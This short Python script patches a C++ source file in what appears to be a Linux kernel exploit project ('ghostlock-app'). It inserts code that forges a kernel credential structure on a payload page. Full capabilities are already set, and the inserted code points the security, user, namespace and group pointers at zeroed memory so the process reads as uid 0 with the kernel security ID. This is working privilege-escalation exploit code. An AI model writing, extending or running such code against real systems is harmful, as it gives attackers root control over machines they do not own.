p = r"ghostlock-app\src\core\support\util.cpp"
s = open(p, encoding='utf-8', newline='').read()
nl = "\r\n" if "\r\n" in s else "\n"

old = "                put64(p, co + 0x40, 0x1ffffffffffULL);      /* cap_bset */"
assert old in s, "cap_bset write not found"

new = nl.join([
    old,
    "                /* The pointer fields (key rings when CONFIG_KEYS is on, then",
    "                 * security, user, user_ns, group_info) are zero in the image and",
    "                 * only filled at runtime.  Point them all at a zeroed area of the",
    "                 * payload page: it is writable, its uids read as 0 and the LSM",
    "                 * blob therefore carries sid 0 (the kernel SID). */",
    "                const uint64_t scratch =",
    "                        static_cast<uint64_t>(base) + co + 0x800ULL;",
    "                for (size_t off = 0x50; off <= 0x88; off += 8) put64(p, co + off, scratch);",
    "                pr_info(\"cred fake pointers -> %#llx\\n\",",
    "                        static_cast<unsigned long long>(scratch));",
])
s = s.replace(old, new, 1)
open(p, 'w', encoding='utf-8', newline='').write(s)
print("fake cred pointers wired to a zeroed page area")
